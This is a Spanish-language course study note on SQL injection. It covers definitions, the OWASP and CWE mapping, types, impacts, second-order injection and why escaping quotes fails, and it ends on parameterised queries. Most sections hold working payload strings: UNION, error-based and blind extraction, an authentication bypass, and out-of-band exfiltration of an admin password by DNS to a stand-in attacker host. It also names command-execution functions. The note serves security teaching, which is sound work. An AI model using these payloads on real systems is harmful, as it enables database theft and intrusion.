# Módulo IX · Objetivo 1 — ¿Qué es SQL Injection? (tipos, impacto y clasificación)

## 1. Definición

Una **inyección SQL (SQLi)** es una vulnerabilidad en la que un atacante logra que **datos** que él controla (un campo de un formulario, un parámetro de la URL, una cabecera HTTP, etc.) sean interpretados por la base como parte de la **consulta SQL** en lugar de como un simple valor. Ocurre porque el programador **arma la consulta concatenando o interpolando la entrada del usuario** dentro del texto SQL:

```csharp
// VULNERABLE
var sql = "SELECT * FROM Usuarios WHERE nombre = '" + entrada + "'";
```

Sin darse cuenta, el programador **mezcla datos y código** en la misma cadena: para el motor todo es un único texto SQL, así que si la entrada trae comillas, operadores o palabras clave, cambia la estructura de la consulta. La defensa correcta es **separar datos de código** con consultas parametrizadas (*prepared statements*), donde el valor viaja aparte y nunca puede alterar la estructura.

## 2. Relación con OWASP y CWE

- **OWASP Top 10 — A03:2021 Injection.** SQLi es el caso más conocido de la categoría *Injection* (que también incluye NoSQL, LDAP, OS command, etc.). En ediciones previas la inyección era la A1; sigue entre los riesgos top por su impacto.
- **CWE-89** — *Improper Neutralization of Special Elements used in an SQL Command ("SQL Injection")*. Es la debilidad concreta: no neutralizar los caracteres especiales de la entrada antes de usarla en un comando SQL.

## 3. Tipos con ejemplo de payload

Asumo una consulta base `... WHERE id = <entrada>` o `... WHERE nombre = '<entrada>'`.

- **In-band por UNION.** El resultado de la consulta se muestra en la página, así que se usa `UNION SELECT` para anexar filas de otras tablas/columnas y leerlas directamente.
  `0 UNION SELECT usuario, contraseña, 3 FROM admin-- -`
  (lo usé en el lab **NSA**: `0 UNION SELECT group_concat(codigo,0x3a,nombre),2,3,4,5 FROM proyectos-- -`).

- **Basada en errores (error-based).** El resultado no se muestra, pero los **mensajes de error** del motor sí; se fuerza un error que incluya el dato buscado.
  SQL Server: `' AND 1=CONVERT(int,(SELECT TOP 1 contraseña FROM admin))-- -`
  MySQL: `' AND extractvalue(1,concat(0x7e,(SELECT contraseña FROM admin LIMIT 1)))-- -`

- **Ciega booleana (boolean-based blind).** No hay datos ni errores visibles, pero la respuesta **cambia** (página normal vs vacía) según si una condición es verdadera. Se extrae bit a bit / carácter a carácter.
  `' AND SUBSTRING((SELECT contraseña FROM admin LIMIT 1),1,1)='a'-- -`
  (si la página responde "normal", el primer carácter es `a`).

- **Ciega por tiempo (time-based blind).** Ni la respuesta cambia; se infiere la condición por el **tiempo** que tarda, usando un retardo condicional.
  MySQL: `' AND IF(SUBSTRING((SELECT contraseña FROM admin),1,1)='a', SLEEP(5), 0)-- -`
  SQL Server: `'; IF (…) WAITFOR DELAY '0:0:5'-- -`

## 4. SQL injection fuera de banda (out-of-band, OOB)

En la OOB los datos **no vuelven por la misma respuesta HTTP** (como sí pasa en in-band), sino que se exfiltran por un **canal distinto y externo** que la base inicia hacia un servidor del atacante, típicamente **DNS** (muy permitido en firewalls de salida) o **HTTP**. Se diferencia de las ciegas en que no hace falta extraer carácter por carácter: se puede sacar el dato de una sola vez incrustándolo en el canal.

Requiere **funciones del motor que generen tráfico de red saliente**:
- **SQL Server:** `xp_dirtree '\\<dato>.atacante.com\x'` (o `master..xp_fileexist`) → provoca una resolución DNS/SMB.
- **Oracle:** `UTL_HTTP.request('http://<dato>.atacante.com')` o `UTL_INADDR.get_host_address`.
- **MySQL:** `LOAD_FILE(CONCAT('\\\\', (SELECT …), '.atacante.com\\x'))` (en Windows, según configuración).

Ejemplo (SQL Server), exfiltrando la contraseña por DNS:
`'; DECLARE @d VARCHAR(200); SELECT @d=(SELECT TOP 1 contraseña FROM admin); EXEC('xp_dirtree ''\\'+@d+'.x.atacante.com\a''')-- -`

Se usa cuando la inyección es **totalmente ciega** (sin salida ni diferencia de respuesta ni tiempo fiable) pero la base **puede salir a la red**. Para recibir la conexión se usa una herramienta que registre las interacciones DNS/HTTP entrantes, por ejemplo **Burp Collaborator** (o un servidor DNS/HTTP propio, interactsh, etc.).

## 5. Impactos más allá de leer datos

Según el payload, los privilegios de la cuenta y el motor, una SQLi puede:
- **Saltear la autenticación** (`' OR '1'='1`): lo hice en el lab **Home Banking** para entrar sin PIN válido.
- **Modificar o borrar datos** (`UPDATE`, `DELETE`, `DROP`) si el contexto permite apilar sentencias.
- **Leer archivos del servidor:** `LOAD_FILE()` en MySQL, `OPENROWSET`/`BULK` en SQL Server, `UTL_FILE` en Oracle.
- **Ejecutar comandos del sistema operativo:** `xp_cmdshell` en SQL Server (si está habilitado) → RCE; en PostgreSQL `COPY ... TO PROGRAM`.

**Por qué el motor y los privilegios cambian el impacto:** cada motor ofrece funciones distintas (xp_cmdshell solo en SQL Server, UTL_HTTP en Oracle…), así que lo "alcanzable" depende del motor. Y aunque la inyección exista, si la **cuenta de la aplicación tiene privilegios mínimos** (solo SELECT/INSERT/UPDATE sobre sus tablas, sin DROP, sin acceso a `xp_cmdshell` ni a lectura de archivos), el atacante podrá leer/alterar datos de la app pero no borrar tablas ni tomar el servidor. El mínimo privilegio no evita la SQLi, pero **acota el daño**.

## 6. Inyección de segundo orden (second-order)

Es cuando el payload **no se ejecuta en la petición que lo introduce**, sino más tarde. Primero el dato malicioso se **guarda** (pasando quizá por una capa que lo almacena de forma segura/escapada), y después **otra parte de la aplicación lo lee y lo vuelve a meter en una consulta sin sanitizar**, y ahí recién detona. Es peligrosa porque el punto de entrada parece seguro y el de ejecución está lejos del input.

**Ejemplo (real, del lab "Logs"):** la aplicación registra el `User-Agent` de cada visita con un `INSERT`. Mandé un User-Agent con payload (`'||(SELECT contraseña FROM users WHERE usuario='admin')||'`). El valor quedó **almacenado**; cuando la página de administración `/logs` leyó y mostró esos registros, se ejecutó el `SELECT` incrustado y la contraseña apareció como "dispositivo". El input (cabecera HTTP) y la ejecución (vista de logs) están en momentos y lugares distintos.

## 7. ¿Escapar las comillas simples (' → '') es defensa suficiente?

**No.** Escapar comillas tapa solo el caso de valores entre comillas, y falla al menos en:

- **Parámetros numéricos sin comillas.** Si la consulta es `... WHERE id = <entrada>` (sin comillas), el atacante no necesita comillas: `id = 0 UNION SELECT …-- -` o `id = 1 OR 1=1` inyecta sin una sola `'`. Me pasó en el lab **NSA**, donde el filtro `type` era numérico. Escapar comillas no hace nada ahí.
- **`ORDER BY` y nombres de identificadores.** La cláusula `ORDER BY <columna>` toma un **nombre de columna**, que no va entre comillas y **no se puede parametrizar** (los parámetros sirven para *valores*, no para identificadores). Escapar comillas no ayuda; hay que validar contra una **lista blanca** de columnas permitidas.
- Además el escape manual es frágil (codificaciones, comentarios, funciones) y fácil de olvidar en algún lugar.

La defensa correcta no es "limpiar" la entrada sino **separar datos de código** con **consultas parametrizadas** (y lista blanca para identificadores como `ORDER BY`), que es lo que aplico en el objetivo de revisión de código.

---

**Referencias:** OWASP Top 10 A03:2021 (Injection); CWE-89; PortSwigger Web Security Academy (SQL injection, incl. blind y OOB).
